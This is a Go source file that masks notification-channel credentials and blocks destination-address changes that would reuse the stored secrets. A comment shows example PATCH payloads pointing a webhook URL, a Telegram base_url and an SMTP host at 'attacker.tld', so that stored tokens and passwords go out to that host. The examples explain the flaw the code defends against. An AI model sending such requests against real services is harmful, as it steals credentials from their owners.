package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix is the marker prefix of masked values. When the API echoes a credential, it replaces the real content with a value carrying this prefix;
// when the update endpoint receives a value with this prefix, it understands it as "keep the original value in the database unchanged".
//
// A prefix is used instead of an empty string or a fixed constant so that a little identifying information can be carried along
// (see MaskedValue), letting the user tell "which bot this is" without re-pasting the secret.
const MaskedPrefix = "__masked__"

// MaskedValue generates a masked value:
//
//	"__masked__"              the original value is too short, so no hint is given
//	"__masked__:…ab12cd"      includes the last 6 characters of the original value as an identifying hint
//
// Exposing only the last 6 characters is a deliberate choice: the identifying part of a webhook URL is in its final segment (e.g. the WeCom key,
// the Feishu bot id), while the prefix is the same for every bot and carries no identifying value. The last 6 characters are not enough
// to reconstruct the credential, but enough for the operator to recognize "that's my group".
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reports whether a value is a masked value (i.e. it was echoed back by the API and not modified).
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returns a copy of the config with the channel's credential fields replaced by masked values.
//
// An unknown channel type returns an empty map instead of the original config: it is better for the UI to show "config unavailable"
// than to echo back the entire raw content, which may contain credentials, when the channel type is not recognized.
// Non-credential fields are kept as they are so the UI can display them normally.
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// Nested structures such as headers are treated as a single credential as a whole: judging each sub-key individually would require every channel
		// to declare its own set of "which sub-keys are credentials" rules, whose complexity far outweighs the benefit.
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials means "the destination address changed, but the caller did not state a position
// on the credential fields". It is returned instead of silently allowing or silently dropping the credentials; the reasoning is in PrepareConfigUpdate.
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // destination keys that changed
	Missing []string // credential keys with no explicit position
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "The destination address (" + strings.Join(e.Changed, ", ") + ") has changed. Re-enter the credential fields (" +
		strings.Join(e.Missing, ", ") + ") as well: either provide new values, or leave them empty to indicate no credential is needed any more. " +
		"Existing credentials are valid only for the previous address, so reusing them would send them to the new address."
}

// PrepareConfigUpdate merges channel config and handles the security-sensitive case of a "destination address change".
//
// It replaces a bare MergeConfig on the channel update path, to close a path that was verified to work:
// the destination address (where messages go) and the credentials (the identity used to send) are two independent fields, and MergeConfig
// always keeps the stored value for "keys not mentioned". So anyone who can PATCH a channel could, by **changing only the address
// and saying nothing about the credentials**, make the server send the real credentials stored in the database to an endpoint they control:
//
//	webhook  {config:{url:"https://attacker.tld"}}  → the original Authorization header is sent out with the request
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<real token>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → hands over the username and password after STARTTLS
//
// This path is completely silent and does not depend on redirects (so refusing cross-host redirects does not stop it),
// and it directly defeats the goal of this package's masking mechanism: "credentials are never echoed back to the browser".
//
// Rule: whenever a destination key is changed to a new value, the caller must explicitly state a position on **every** credential key:
//   - give a new value → use the new value
//   - explicitly pass an empty string → the field no longer needs a credential (keeps the clear semantics)
//   - echo the masked value back unchanged / simply omit the key → rejected
//
// The third case is also rejected because a "masked value" means exactly "reuse the old credential", and the old credential
// is valid only for the old address. This deliberately does not "automatically discard credentials": for optional credential fields
// (the webhook's headers, the email's password), that would silently turn into "auth gone but the endpoint still returns 200",
// which is harder to debug than an error. It is better to make the operator enter it once more.
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("unregistered channel type: %q", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// If a non-string credential value (such as webhook headers, which is an object) embeds a masked literal,
	// the caller has stuffed the "keep the original" sentinel inside the struct. MergeConfig only recognizes "a string
	// with the prefix" as masked; this shape would be stored as a plain object unchanged, so the literal "__masked__" would really land
	// in the database, and later authentication would silently break with no error. It is better to reject it.
	//
	// This check must come **first**: when the address is unchanged the function returns early, so placing it later would only
	// cover the "address changed" path (the first version was placed wrongly this way, and a test caught it directly).
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// Find the destination keys that were actually changed. A masked value counts as "unchanged".
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// The address is unchanged, so do a normal merge (masked values keep the original, empty strings clear, others overwrite).
		return MergeConfig(stored, incoming), nil
	}

	// The address changed: require an explicit position on every credential key.
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejects submissions that embed the masked sentinel inside non-string structures.
//
// The masking mechanism assumes that "the whole value is a string". For object fields such as webhook headers,
// they can only be masked as a whole (written as the string "__masked__") or submitted as a whole; stuffing the sentinel inside an object
// can neither express "keep unchanged" nor avoid being stored in the database as a real value.
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("the content of the %s field contains a masked marker (%q). Either leave this whole field empty to keep the existing value, or submit the whole field as a new value; a masked marker cannot be embedded inside the structure",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue compares whether two config values are equivalent. Comparing via JSON serialization handles type differences along the way:
// a port submitted by the frontend is a number, while the value read back from the database is a float64, so a direct == would give a false mismatch.
//
// "Empty" must be normalized before comparing: in this config model an empty string and "key absent" are the same state,
// because MergeConfig treats an empty string as an explicit clear and deletes the key. Without normalization, an optional destination field that is
// always left empty (Telegram's base_url is the only such field: empty means the official address) would take this path:
//
//	created with base_url:""  →  the first save has MergeConfig delete the key
//	→ on the second save, incoming is "" and stored lacks the key, so it is judged as "address changed"
//	→ the credential is a masked value → 400 "destination address changed; re-enter the credential fields as well"
//
// Every save after that fails, unless the user re-pastes the bot token, even though they changed nothing.
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determines whether a config value is "empty".
// The criterion must match MergeConfig's clear check (strings.TrimSpace(s) == ""),
// otherwise there is a gap where "MergeConfig thinks it should be deleted, but sameConfigValue thinks it has a value".
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig merges incoming on top of stored, to update channel config.
//
// Rules:
//   - a key whose value in incoming is masked → keep the original value from stored (the user did not change this field)
//   - a key whose value in incoming is an empty string → treated as an explicit clear; delete the key
//   - other keys → overwrite with the value from incoming
//   - keys present in stored but absent from incoming → kept (partial-update semantics)
//
// Whether an empty string counts as "clear" must be explicit: the frontend form submits unfilled fields as empty strings,
// and if that were written as a valid value, fields that are "left empty to keep the original" would really be cleared.
// Explicit clearing is chosen here, because a user who needs to clear a wrongly set field has no other way to express it
// (omitting the field could distinguish "not provided" from "provided as empty", but the UI does not need that distinction).
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // masked value = unchanged; keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
